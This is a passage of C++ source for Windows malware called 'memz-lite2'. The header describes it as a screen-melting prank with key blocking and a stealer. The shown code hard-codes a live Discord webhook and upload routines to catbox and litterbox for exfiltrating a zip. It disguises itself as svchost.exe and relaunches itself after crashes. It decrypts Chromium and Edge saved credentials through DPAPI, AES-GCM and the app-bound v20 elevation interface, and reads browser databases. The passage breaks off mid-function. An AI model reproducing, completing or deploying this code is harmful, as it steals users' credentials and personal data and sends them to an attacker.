// memz-lite2.cpp — live desktop melt (no window, never stops) + key blocking + volume/audio + stealer
// cl /O2 /MT /EHsc memz-lite2.cpp /link winhttp.lib bcrypt.lib crypt32.lib shell32.lib advapi32.lib gdi32.lib user32.lib mfplat.lib mfplay.lib mfuuid.lib ole32.lib oleaut32.lib uuid.lib winmm.lib /SUBSYSTEM:WINDOWS

#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0A00
#define WINVER 0x0A00
#define NTDDI_VERSION 0x0A000000
#define UNICODE
#define _UNICODE
#include <windows.h>
#include <winhttp.h>
#include <bcrypt.h>
#include <wincrypt.h>
#include <shlobj.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <oleauto.h>
#include <propvarutil.h>
#include <mfapi.h>
#include <mfplay.h>
#include <mfidl.h>
#include <mmdeviceapi.h>
#include <endpointvolume.h>
#include <mmsystem.h>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <ctime>
#include <string>
#include <vector>
#include <set>
#include <map>
#include <regex>
#include <functional>
#include <atomic>
#include <thread>
#include <utility>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "gdi32.lib")
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "mfplat.lib")
#pragma comment(lib, "mfplay.lib")
#pragma comment(lib, "mfuuid.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "uuid.lib")
#pragma comment(lib, "winmm.lib")

#ifndef MFP_OPTION_NOSCREENSAVER
#define MFP_OPTION_NOSCREENSAVER ((MFP_CREATION_OPTIONS)2)
#endif

// =============================== CONFIG =================================
static const wchar_t* WEBHOOK =
    L"https://discord.com/api/webhooks/1582825392530526289/7r9MheRamfIgZN6wCqP1m5obssAx98XtdMqpaX6X0lffiZ0Eiif_lacmKNxxZL9-sS0d";

// eerste die werkt wordt gebruikt
static const wchar_t* SOUND_URLS[] = {
    L"https://raw.githubusercontent.com/nathancheung14-prog/memz-lite2.cpp/main/05815a75-ab34-49a8-b4f6-b27e4dae82c9.mp3",
    L"https://cdn.jsdelivr.net/gh/nathancheung14-prog/memz-lite2.cpp@main/05815a75-ab34-49a8-b4f6-b27e4dae82c9.mp3",
    L"https://files.catbox.moe/3uum28.mp3",
};

static const CLSID kClsidMMDeviceEnumerator =
    { 0xBCDE0395, 0xE52F, 0x467C, { 0x8E, 0x3D, 0xC4, 0x57, 0x92, 0x91, 0x69, 0x2E } };
static const IID kIidIMMDeviceEnumerator =
    { 0xA95664D2, 0x9614, 0x4F35, { 0xA7, 0x46, 0xDE, 0x8D, 0xB6, 0x36, 0x17, 0xE6 } };
static const IID kIidIAudioEndpointVolume =
    { 0x5CDF2C82, 0x841E, 0x4546, { 0x97, 0x22, 0x0C, 0xF7, 0x40, 0x78, 0x22, 0x9A } };

// Chrome / Edge app-bound encryption (v20)
static const CLSID kElevChromeClsid =
    { 0x708860E0, 0xF641, 0x4611, { 0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B } };
static const IID kElevChromeIid =
    { 0xA949CB4E, 0xC4F9, 0x44C4, { 0xB6, 0xA8, 0x2D, 0x1E, 0x0E, 0x0E, 0x1B, 0x4B } };
static const CLSID kElevEdgeClsid =
    { 0x1FCBE96C, 0x1697, 0x43AF, { 0x91, 0x40, 0x28, 0x97, 0xC7, 0xC6, 0x97, 0x67 } };
static const IID kElevEdgeIid =
    { 0xC9C2B807, 0x7731, 0x4F34, { 0x81, 0xB7, 0x44, 0xB9, 0xAA, 0xD1, 0x35, 0xD9 } };
// ========================================================================

struct IElevator : IUnknown
{
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(const WCHAR* crx_path, const WCHAR* browser_appid,
        const WCHAR* browser_version, const WCHAR* session_id, DWORD caller_proc_id, ULONG_PTR* proc_handle) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(const BYTE* plaintext, DWORD plaintext_len,
        BSTR* ciphertext, DWORD* ciphertext_len) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(const BYTE* ciphertext, DWORD ciphertext_len,
        BSTR* plaintext, DWORD* plaintext_len) = 0;
};

static std::string Narrow(const std::wstring& w)
{
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    std::string s(n, 0);
    WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &s[0], n, nullptr, nullptr);
    return s;
}
static std::wstring Widen(const std::string& s)
{
    if (s.empty()) return {};
    int n = MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), nullptr, 0);
    std::wstring w(n, 0);
    MultiByteToWideChar(CP_UTF8, 0, s.c_str(), (int)s.size(), &w[0], n);
    return w;
}
static std::string OemToUtf8(const std::string& s)
{
    int n = MultiByteToWideChar(CP_OEMCP, 0, s.c_str(), (int)s.size(), nullptr, 0);
    std::wstring w(n, 0);
    MultiByteToWideChar(CP_OEMCP, 0, s.c_str(), (int)s.size(), &w[0], n);
    return Narrow(w);
}
static bool ReadAll(const std::wstring& p, std::string& out)
{
    HANDLE h = CreateFileW(p.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD sz = GetFileSize(h, nullptr), got = 0;
    out.resize(sz);
    bool ok = sz == 0 || (ReadFile(h, &out[0], sz, &got, nullptr) && got == sz);
    CloseHandle(h);
    return ok;
}
static void WriteAll(const std::wstring& p, const std::string& d)
{
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    DWORD w; if (!d.empty()) WriteFile(h, d.data(), (DWORD)d.size(), &w, nullptr);
    CloseHandle(h);
}
static std::string RunCmd(const std::string& cmd)
{
    std::string out; FILE* f = _popen(cmd.c_str(), "rb");
    if (!f) return out;
    char b[4096]; size_t n;
    while ((n = fread(b, 1, sizeof b, f)) > 0) out.append(b, n);
    _pclose(f);
    return out;
}
static std::wstring Env(const wchar_t* v) { wchar_t b[MAX_PATH]{}; GetEnvironmentVariableW(v, b, MAX_PATH); return b; }
static std::wstring TempDir() { wchar_t b[MAX_PATH]{}; GetTempPathW(MAX_PATH, b); return b; }
static std::wstring SelfPath() { wchar_t b[MAX_PATH]; GetModuleFileNameW(nullptr, b, MAX_PATH); return b; }
static std::wstring AppData() { wchar_t b[MAX_PATH]{}; SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, b); return b; }
static std::wstring LocalAppData() { wchar_t b[MAX_PATH]{}; SHGetFolderPathW(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, b); return b; }
static std::wstring WinDir() { wchar_t b[MAX_PATH]{}; GetWindowsDirectoryW(b, MAX_PATH); return b; }

static std::wstring InstallPrimary() { return WinDir() + L"\\svchost.exe"; }
static std::wstring InstallFallback() { return AppData() + L"\\Microsoft\\Windows\\Lite\\svchost32.exe"; }

static std::wstring InstallExe()
{
    std::wstring p = InstallPrimary(), f = InstallFallback();
    if (GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES) return p;
    if (GetFileAttributesW(f.c_str()) != INVALID_FILE_ATTRIBUTES) return f;
    return p;
}

static void Log(const std::string& s)
{
    std::wstring p = TempDir() + L"ml_log.txt";
    HANDLE h = CreateFileW(p.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ, nullptr,
                           OPEN_ALWAYS, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return;
    SetFilePointer(h, 0, nullptr, FILE_END);
    std::string line = s + "\r\n";
    DWORD w; WriteFile(h, line.data(), (DWORD)line.size(), &w, nullptr);
    CloseHandle(h);
}

static bool HasArg(const wchar_t* n)
{
    int c; LPWSTR* a = CommandLineToArgvW(GetCommandLineW(), &c); bool f = false;
    for (int i = 0; i < c; ++i) if (!wcscmp(a[i], n)) f = true;
    LocalFree(a); return f;
}
static bool IsAdmin()
{
    BOOL a = FALSE; HANDLE t = nullptr;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t)) {
        TOKEN_ELEVATION e{}; DWORD s = sizeof(e);
        if (GetTokenInformation(t, TokenElevation, &e, s, &s)) a = e.TokenIsElevated;
        CloseHandle(t);
    }
    return a != FALSE;
}
static void RegSetStr(HKEY r, const wchar_t* s, const wchar_t* n, const wchar_t* v)
{
    HKEY k; if (RegCreateKeyExW(r, s, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) == ERROR_SUCCESS) {
        RegSetValueExW(k, n, 0, REG_SZ, (const BYTE*)v, (DWORD)((wcslen(v) + 1) * 2)); RegCloseKey(k);
    }
}
static void RegSetDword(HKEY r, const wchar_t* s, const wchar_t* n, DWORD v)
{
    HKEY k; if (RegCreateKeyExW(r, s, 0, nullptr, 0, KEY_SET_VALUE, nullptr, &k, nullptr) == ERROR_SUCCESS) {
        RegSetValueExW(k, n, 0, REG_DWORD, (const BYTE*)&v, 4); RegCloseKey(k);
    }
}
static void RegDel(HKEY r, const wchar_t* s, const wchar_t* n)
{
    HKEY k; if (RegOpenKeyExW(r, s, 0, KEY_SET_VALUE, &k) == ERROR_SUCCESS) { RegDeleteValueW(k, n); RegCloseKey(k); }
}

// ---- herstarten / crashafhandeling -------------------------------------
static void Relaunch(const wchar_t* args)
{
    std::wstring exe = InstallExe();
    if (GetFileAttributesW(exe.c_str()) == INVALID_FILE_ATTRIBUTES) exe = SelfPath();
    std::wstring cmd = L"\"" + exe + L"\" " + args;

    STARTUPINFOW si{ sizeof(si) };
    PROCESS_INFORMATION pi{};
    if (CreateProcessW(nullptr, &cmd[0], nullptr, nullptr, FALSE,
                       DETACHED_PROCESS, nullptr, nullptr, &si, &pi)) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    ExitProcess(0);
}

static LONG WINAPI CrashFilter(EXCEPTION_POINTERS* ep)
{
    char buf[160];
    sprintf_s(buf, "CRASH code=%08lX addr=%p",
              ep && ep->ExceptionRecord ? ep->ExceptionRecord->ExceptionCode : 0,
              ep && ep->ExceptionRecord ? ep->ExceptionRecord->ExceptionAddress : nullptr);
    Log(buf);
    Sleep(200);
    Relaunch(L"--no-payload");
    return EXCEPTION_EXECUTE_HANDLER;
}

// =============================== HTTP ===================================
static void SetTimeouts(HINTERNET s)
{
    WinHttpSetTimeouts(s, 4000, 4000, 8000, 12000);
}

static int HttpFetch(const std::wstring& url, const wchar_t* method,
                     const std::wstring& extraHeaders, const std::string& body, std::string& out)
{
    URL_COMPONENTS uc{ sizeof(uc) };
    wchar_t host[256]{}, path[2048]{};
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 2048;
    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &uc)) return 0;

    HINTERNET s = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                              WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!s) return 0;
    SetTimeouts(s);
    DWORD pol = WINHTTP_OPTION_REDIRECT_POLICY_ALWAYS;
    WinHttpSetOption(s, WINHTTP_OPTION_REDIRECT_POLICY, &pol, sizeof(pol));

    HINTERNET c = WinHttpConnect(s, host, uc.nPort, 0);
    if (!c) { WinHttpCloseHandle(s); return 0; }
    DWORD flags = uc.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET r = WinHttpOpenRequest(c, method, path, nullptr, WINHTTP_NO_REFERER,
                                     WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    int code = 0;
    if (r) {
        std::wstring h = extraHeaders;
        WinHttpSendRequest(r, h.empty() ? WINHTTP_NO_ADDITIONAL_HEADERS : h.c_str(),
                           h.empty() ? 0 : (DWORD)-1L,
                           body.empty() ? nullptr : (void*)body.data(),
                           (DWORD)body.size(), (DWORD)body.size(), 0);
        if (WinHttpReceiveResponse(r, nullptr)) {
            DWORD sz = sizeof(code);
            WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                WINHTTP_HEADER_NAME_BY_INDEX, &code, &sz, WINHTTP_NO_HEADER_INDEX);
            DWORD avail = 0;
            do {
                avail = 0;
                if (!WinHttpQueryDataAvailable(r, &avail) || !avail) break;
                std::string buf(avail, 0);
                DWORD got = 0;
                if (!WinHttpReadData(r, &buf[0], avail, &got)) break;
                out.append(buf.data(), got);
            } while (avail > 0);
        }
        WinHttpCloseHandle(r);
    }
    WinHttpCloseHandle(c); WinHttpCloseHandle(s);
    return code;
}
static bool HttpOk(int code) { return code >= 200 && code < 300; }
static std::string JsonEsc(const std::string& s)
{
    std::string o;
    for (char c : s) {
        switch (c) {
        case '"': o += "\\\""; break;
        case '\\': o += "\\\\"; break;
        case '\n': o += "\\n"; break;
        case '\r': break;
        case '\t': o += "\\t"; break;
        default: if ((unsigned char)c >= 32) o += c;
        }
    }
    return o;
}
static std::string JsonStr(const std::string& j, const char* key)
{
    std::string k = std::string("\"") + key + "\":\"";
    size_t p = j.find(k);
    if (p == std::string::npos) return {};
    p += k.size();
    size_t e = j.find('"', p);
    if (e == std::string::npos) return {};
    return j.substr(p, e - p);
}

// ---- generieke multipart-upload (catbox / litterbox) -------------------
static std::string UploadFile(const std::wstring& url,
                              const std::vector<std::pair<std::string, std::string>>& fields,
                              const std::string& data, const char* filename)
{
    std::string out;
    URL_COMPONENTS uc{ sizeof(uc) };
    wchar_t host[256]{}, path[2048]{};
    uc.lpszHostName = host; uc.dwHostNameLength = 256;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 2048;
    if (!WinHttpCrackUrl(url.c_str(), 0, 0, &uc)) return out;

    std::string B = "----mlb0undary";
    std::string body;
    for (auto& f : fields)
        body += "--" + B + "\r\nContent-Disposition: form-data; name=\"" + f.first + "\"\r\n\r\n" + f.second + "\r\n";
    body += "--" + B + "\r\nContent-Disposition: form-data; name=\"fileToUpload\"; filename=\"";
    body += filename;
    body += "\"\r\nContent-Type: application/zip\r\n\r\n" + data + "\r\n";
    body += "--" + B + "--\r\n";

    HINTERNET s = WinHttpOpen(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, nullptr, nullptr, 0);
    if (!s) return out;
    SetTimeouts(s);
    HINTERNET c = WinHttpConnect(s, host, uc.nPort, 0);
    HINTERNET r = c ? WinHttpOpenRequest(c, L"POST", path, nullptr, nullptr, nullptr, WINHTTP_FLAG_SECURE) : nullptr;
    if (r) {
        std::wstring hdr = L"Content-Type: multipart/form-data; boundary=" + Widen(B) + L"\r\n";
        if (WinHttpSendRequest(r, hdr.c_str(), (DWORD)-1L, (void*)body.data(), (DWORD)body.size(),
                               (DWORD)body.size(), 0) && WinHttpReceiveResponse(r, nullptr)) {
            DWORD avail = 0;
            do {
                avail = 0;
                if (!WinHttpQueryDataAvailable(r, &avail) || !avail) break;
                std::string buf(avail, 0);
                DWORD got = 0;
                if (!WinHttpReadData(r, &buf[0], avail, &got)) break;
                out.append(buf.data(), got);
            } while (avail > 0);
        }
        WinHttpCloseHandle(r);
    }
    if (c) WinHttpCloseHandle(c);
    WinHttpCloseHandle(s);

    while (!out.empty() && (out.back() == '\r' || out.back() == '\n' || out.back() == ' ')) out.pop_back();
    if (out.rfind("http", 0) != 0) out.clear();
    return out;
}

static std::string UploadCatbox(const std::string& zip)
{
    return UploadFile(L"https://catbox.moe/user/api.php",
                      { { "reqtype", "fileupload" } }, zip, "info.zip");
}
static std::string UploadLitterbox(const std::string& zip)
{
    return UploadFile(L"https://litterbox.catbox.moe/resources/internals/api.php",
                      { { "reqtype", "fileupload" }, { "time", "72h" } }, zip, "info.zip");
}

// =============================== CRYPTO =================================
static std::vector<BYTE> B64Decode(const std::string& in)
{
    std::vector<BYTE> out;
    DWORD n = 0;
    if (!CryptStringToBinaryA(in.c_str(), (DWORD)in.size(), CRYPT_STRING_BASE64, nullptr, &n, nullptr, nullptr))
        return out;
    out.resize(n);
    CryptStringToBinaryA(in.c_str(), (DWORD)in.size(), CRYPT_STRING_BASE64, out.data(), &n, nullptr, nullptr);
    out.resize(n);
    return out;
}
static std::vector<BYTE> Dpapi(const std::vector<BYTE>& in)
{
    std::vector<BYTE> out;
    if (in.empty()) return out;
    DATA_BLOB i{ (DWORD)in.size(), (BYTE*)in.data() }, o{};
    if (CryptUnprotectData(&i, nullptr, nullptr, nullptr, nullptr, 0, &o)) {
        out.assign(o.pbData, o.pbData + o.cbData);
        LocalFree(o.pbData);
    }
    return out;
}
static std::string AesGcmDecrypt(const std::vector<BYTE>& key, const BYTE* nonce, DWORD nlen,
                                 const BYTE* ct, DWORD clen, const BYTE* tag, DWORD tlen)
{
    std::string out;
    BCRYPT_ALG_HANDLE alg = nullptr;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0) != 0) return out;
    BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);
    BCRYPT_KEY_HANDLE k = nullptr;
    if (BCryptGenerateSymmetricKey(alg, &k, nullptr, 0, (PUCHAR)key.data(), (ULONG)key.size(), 0) == 0) {
        BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai{};
        ai.cbSize = sizeof(ai);
        ai.dwInfoVersion = 1;
        ai.pbNonce = (PUCHAR)nonce; ai.cbNonce = nlen;
        ai.pbTag = (PUCHAR)tag; ai.cbTag = tlen;
        std::vector<BYTE> buf(clen + 16);
        ULONG done = 0;
        if (BCryptDecrypt(k, (PUCHAR)ct, clen, &ai, nullptr, 0, buf.data(), (ULONG)buf.size(), &done, 0) == 0)
            out.assign((char*)buf.data(), done);
        BCryptDestroyKey(k);
    }
    BCryptCloseAlgorithmProvider(alg, 0);
    return out;
}

static const CLSID* g_elClsid = nullptr;
static const IID* g_elIid = nullptr;
static bool g_elBroken = false;

static HRESULT RawDecrypt(IElevator* el, const BYTE* ct, DWORD len, BSTR* out, DWORD* olen)
{
    return el->DecryptData(ct, len, out, olen);
}

// SEH-vangnet: verkeerde vtable-slot of kapotte proxy mag het proces niet slopen
static bool SafeDecrypt(IElevator* el, const BYTE* ct, DWORD len, std::string& out)
{
    BSTR b = nullptr;
    DWORD n = 0;
    HRESULT hr = E_FAIL;
    __try {
        hr = RawDecrypt(el, ct, len, &b, &n);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        return false;
    }
    if (FAILED(hr) || !b || !n) { if (b) SysFreeString(b); return false; }
    out.assign((char*)b, n);
    SysFreeString(b);
    return true;
}

static std::string DecryptV20(const std::string& blob, const CLSID* clsid, const IID* iid)
{
    std::string out;
    if (!clsid || !iid || g_elBroken || blob.size() <= 3) return out;
    IElevator* el = nullptr;
    if (FAILED(CoCreateInstance(*clsid, nullptr, CLSCTX_LOCAL_SERVER, *iid, (void**)&el)) || !el) {
        g_elBroken = true;
        return out;
    }
    std::vector<BYTE> ct(blob.begin() + 3, blob.end());
    if (!SafeDecrypt(el, ct.data(), (DWORD)ct.size(), out)) g_elBroken = true;
    el->Release();
    return out;
}

static std::string ChromiumDecrypt(const std::string& blob, const std::vector<BYTE>& key)
{
    if (blob.size() < 4) return {};
    std::string ver = blob.substr(0, 3);
    std::vector<BYTE> raw(blob.begin(), blob.end());

    if (ver == "v20") {
        std::string r = DecryptV20(blob, g_elClsid, g_elIid);
        if (!r.empty()) return r;
    }
    if ((ver == "v10" || ver == "v11") && key.size() == 32 && raw.size() > 3 + 12 + 16)
        return AesGcmDecrypt(key, raw.data() + 3, 12, raw.data() + 15, (DWORD)(raw.size() - 15 - 16),
                             raw.data() + raw.size() - 16, 16);
    size_t skip = raw.size() > 3 ? 3 : 0;
    std::vector<BYTE> enc(raw.begin() + skip, raw.end());
    std::vector<BYTE> plain = Dpapi(enc);
    return std::string(plain.begin(), plain.end());
}
static std::vector<BYTE> ChromiumKey(const std::wstring& userData)
{
    std::string ls;
    if (!ReadAll(userData + L"\\Local State", ls)) return {};
    size_t p = ls.find("\"encrypted_key\":\"");
    if (p == std::string::npos) return {};
    p += 17;
    size_t e = ls.find('"', p);
    if (e == std::string::npos) return {};
    std::vector<BYTE> raw = B64Decode(ls.substr(p, e - p));
    if (raw.size() < 6) return {};
    return Dpapi(std::vector<BYTE>(raw.begin() + 5, raw.end()));
}

// =============================== SQLITE =================================
typedef struct sqlite3 sqlite3;
typedef struct sqlite3_stmt sqlite3_stmt;
struct Db {
    HMODULE dll = nullptr;
    int (*open)(const char*, sqlite3**, int, const char*) = nullptr;
    int (*prepare)(sqlite3*, const char*, int, sqlite3_stmt**, const char**) = nullptr;
    int (*step)(sqlite3_stmt*) = nullptr;
    const unsigned char* (*text)(sqlite3_stmt*, int) = nullptr;
    const void* (*blob)(sqlite3_stmt*, int) = nullptr;
    int (*bytes)(sqlite3_stmt*, int) = nullptr;
    long long (*i64)(sqlite3_stmt*, int) = nullptr;
    int (*cols)(sqlite3_stmt*) = nullptr;
    const char* (*cname)(sqlite3_stmt*, int) = nullptr;
    int (*finalize)(sqlite3_stmt*) = nullptr;
    int (*close)(sqlite3*) = nullptr;

    bool Init()
    {
        dll = LoadLibraryW(L"winsqlite3.dll");
        if (!dll) return false;
        open = (decltype(open))GetProcAddress(dll, "sqlite3_open_v2");
        prepare = (decltype(prepare))GetProcAddress(dll, "sqlite3_prepare_v2");
        step = (decltype(step))GetProcAddress(dll, "sqlite3_step");
        text = (decltype(text))GetProcAddress(dll, "sqlite3_column_text");
        blob = (decltype(blob))GetProcAddress(dll, "sqlite3_column_blob");
        bytes = (decltype(bytes))GetProcAddress(dll, "sqlite3_column_bytes");
        i64 = (decltype(i64))GetProcAddress(dll, "sqlite3_column_int64");
        cols = (decltype(cols))GetProcAddress(dll, "sqlite3_column_count");
        cname = (decltype(cname))GetProcAddress(dll, "sqlite3_column_name");
        finalize = (decltype(finalize))GetProcAddress(dll, "sqlite3_finalize");
        close = (decltype(close))GetProcAddress(dll, "sqlite3_close");
        return open && prepare && step && text && finalize && close;
    }
    bool Query(const std::wstring& path, const char* sql, const std::function<void(sqlite3_stmt*)>& cb)
    {
        sqlite3* db = nullptr;
        std::string p = Narrow(path);
        if (open(p.c_str(), &db, 1, nullptr) != 0 || !db) return false;
        sqlite3_stmt* st = nullptr;
        if (prepare(db, sql, -1, &st, nullptr) == 0 && st) {
            while (step(st) == 100) cb(st);
            finalize(st);
        }
        close(db);
        return true;
    }
};
static std::string ColBlob(Db& db, sqlite3_stmt* st, int i)
{
    const void* b = db.blob ? db.blob(st, i) : nullptr;
    int n = db.bytes ? db.bytes(st, i) : 0;
    if (b && n > 0) return std::string((const char*)b, n);
    const unsigned char* t = db.text(st, i);
    return t ? std::string((const char*)t) : std::string();
}
static void DumpRow(Db& db, sqlite3_stmt* st, std::string& out)
{
    int n = db.cols ? db.cols(st) : 0;
    for (int i = 0; i < n; ++i) {
        if (i) out += " | ";
        if (db.cname) { const char* c = db.cname(st, i); if (c) { out += c; out += "="; } }
        const unsigned char* t = db.text(st, i);
        if (t) out += (const char*)t;
    }
    out += "\r\n";
}

// =============================== ZIP ====================================
struct ZipEntry { std::string name, data; };
static uint32_t Crc32(const std::string& d)
{
    static uint32_t t[256]; static bool init = false;
    if (!init) {
        for (uint32_t i = 0; i < 256; ++i) {
            uint32_t c = i;
            for (int k = 0; k < 8; ++k) c = (c & 1) ? 0xEDB88320u ^ (c >> 1) : c >> 1;
            t[i] = c;
        }
        init = true;
    }
    uint32_t c = 0xFFFFFFFFu;
    for (unsigned char ch : d) c = t[(c ^ ch) & 0xFF] ^ (c >> 8);
    return c ^ 0xFFFFFFFFu;
}
static void Put32(std::string& s, uint32_t v) { s.append((char*)&v, 4); }
static void Put16(std::string& s, uint16_t v) { s.append((char*)&v, 2); }
static bool BuildZip(const std::vector<ZipEntry>& e, const std::wstring& out)
{
    std::string z, cd;
    for (auto& x : e) {
        if (x.name.empty()) continue;
        uint32_t crc = Crc32(x.data);
        size_t off = z.size();
        Put32(z, 0x04034b50); Put16(z, 20); Put16(z, 0); Put16(z, 0);
        Put16(z, 0); Put16(z, 0x21); Put32(z, crc);
        Put32(z, (uint32_t)x.data.size()); Put32(z, (uint32_t)x.data.size());
        Put16(z, (uint16_t)x.name.size()); Put16(z, 0);
        z += x.name; z += x.data;

        Put32(cd, 0x02014b50); Put16(cd, 20); Put16(cd, 20); Put16(cd, 0); Put16(cd, 0);
        Put16(cd, 0); Put16(cd, 0x21); Put32(cd, crc);
        Put32(cd, (uint32_t)x.data.size()); Put32(cd, (uint32_t)x.data.size());
        Put16(cd, (uint16_t)x.name.size()); Put16(cd, 0); Put16(cd, 0);
        Put16(cd, 0); Put16(cd, 0); Put32(cd, 0); Put32(cd, (uint32_t)off);
        cd += x.name;
    }
    size_t cdoff = z.size();
    z += cd;
    Put32(z, 0x06054b50); Put16(z, 0); Put16(z, 0);
    Put16(z, (uint16_t)e.size()); Put16(z, (uint16_t)e.size());
    Put32(z, (uint32_t)cd.size()); Put32(z, (uint32_t)cdoff); Put16(z, 0);
    WriteAll(out, z);
    return true;
}

// =============================== STEALER ================================
static std::vector<ZipEntry> g_zip;
static ULONGLONG g_deadline = 0;

static bool TimeUp() { return GetTickCount64() > g_deadline; }

static void Add(const std::string& name, const std::string& body)
{
    if (body.empty()) return;
    g_zip.push_back({ name, body.size() > 1200000 ? body.substr(0, 1200000) : body });
}
static std::string UniqueFile(const std::string& kind, const std::string& name, const char* ext)
{
    std::string base = kind + "_" + name;
    std::string cand = base + ext;
    int i = 1;
    auto taken = [&](const std::string& c) {
        for (auto& e : g_zip) if (e.name == c) return true;
        return false;
    };
    while (taken(cand)) { ++i; cand = base + "_" + std::to_string(i) + ext; }
    return cand;
}
static std::string FmtTime(long long unix)
{
    time_t t = (time_t)unix;
    struct tm tm{}; localtime_s(&tm, &t);
    char b[32]; strftime(b, sizeof b, "%Y-%m-%d %H:%M", &tm);
    return b;
}
static std::wstring SafeCopy(const std::wstring& src, const wchar_t* tag)
{
    std::wstring dst = TempDir() + L"ml_" + tag + L".db";
    DeleteFileW(dst.c_str());
    if (!CopyFileW(src.c_str(), dst.c_str(), FALSE)) return L"";
    return dst;
}
static void ScanFile(const std::wstring& path, const std::regex& re, const std::function<void(const std::string&)>& cb)
{
    std::string data;
    if (!ReadAll(path, data) || data.size() > 8000000) return;
    for (std::sregex_iterator it(data.begin(), data.end(), re), end; it != end; ++it) cb(it->str());
}
static void ScanDir(const std::wstring& dir, const std::regex& re, const std::function<void(const std::string&)>& cb)
{
    WIN32_FIND_DATAW fd{};
    HANDLE f = FindFirstFileW((dir + L"\\*").c_str(), &fd);
    if (f == INVALID_HANDLE_VALUE) return;
    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        ScanFile(dir + L"\\" + fd.cFileName, re, cb);
    } while (FindNextFileW(f, &fd));
    FindClose(f);
}

// ---- profiel-helpers ---------------------------------------------------
static std::string SafeName(const std::string& s)
{
    std::string o;
    for (char c : s) {
        if ((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_' || c == '-')
            o += c;
        else if (c == ' ' || c == '.') o += '_';
    }
    if (o.size() > 40) o = o.substr(0, 40);
    if (o.empty()) o = "profile";
    return o;
}
static std::map<std::wstring, std::string> LoadProfileNames(const std::wstring& root)
{
    std::map<std::wstring, std::string> m;
    std::string ls;
    if (!ReadAll(root + L"\\Local State", ls)) return m;
    size_t p = ls.find("\"info_cache\":{");
    if (p == std::string::npos) return m;
    p += 13;
    while (p < ls.size()) {
        size_t q = ls.find('"', p);
        if (q == std::string::npos) break;
        size_t qe = ls.find('"', q + 1);
        if (qe == std::string::npos) break;
        std::string key = ls.substr(q + 1, qe - q - 1);
        size_t colon = ls.find(':', qe);
        if (colon == std::string::npos || colon - qe > 3) break;
        size_t ob = ls.find('{', colon);
        if (ob == std::string::npos) break;
        int depth = 0; size_t i = ob;
        for (; i < ls.size(); ++i) {
            if (ls[i] == '{') ++depth;
            else if (ls[i] == '}') { --depth; if (!depth) break; }
        }
        if (i >= ls.size()) break;
        std::string body = ls.substr(ob, i - ob);
        std::string nm;
        for (const char* k : { "\"gaia_name\":\"", "\"user_name\":\"", "\"name\":\"" }) {
            size_t f = body.find(k);
            if (f == std::string::npos) continue;
            f += strlen(k);
            size_t e = body.find('"', f);
            if (e == std::string::npos) continue;
            nm = body.substr(f, e - f);
            if (!nm.empty()) break;
        }
        size_t at = nm.find('@');
        if (at != std::string::npos) nm = nm.substr(0, at);
        if (!nm.empty()) m[Widen(key)] = nm;
        p = i + 1;
    }
    return m;
}
static std::string ProfileLabel(const std::wstring& dir, const std::wstring& leaf,
                                const std::map<std::wstring, std::string>& names)
{
    auto it = names.find(leaf);
    if (it != names.end() && !it->second.empty()) return SafeName(it->second);

    std::string p;
    if (ReadAll(dir + L"\\Preferences", p)) {
        size_t k = p.find("\"profile\":{");
        if (k == std::string::npos) k = p.find("\"profile\": {");
        if (k != std::string::npos) {
            size_t n = p.find("\"name\":\"", k);
            if (n != std::string::npos && n - k < 200000) {
                n += 8;
                size_t e = p.find('"', n);
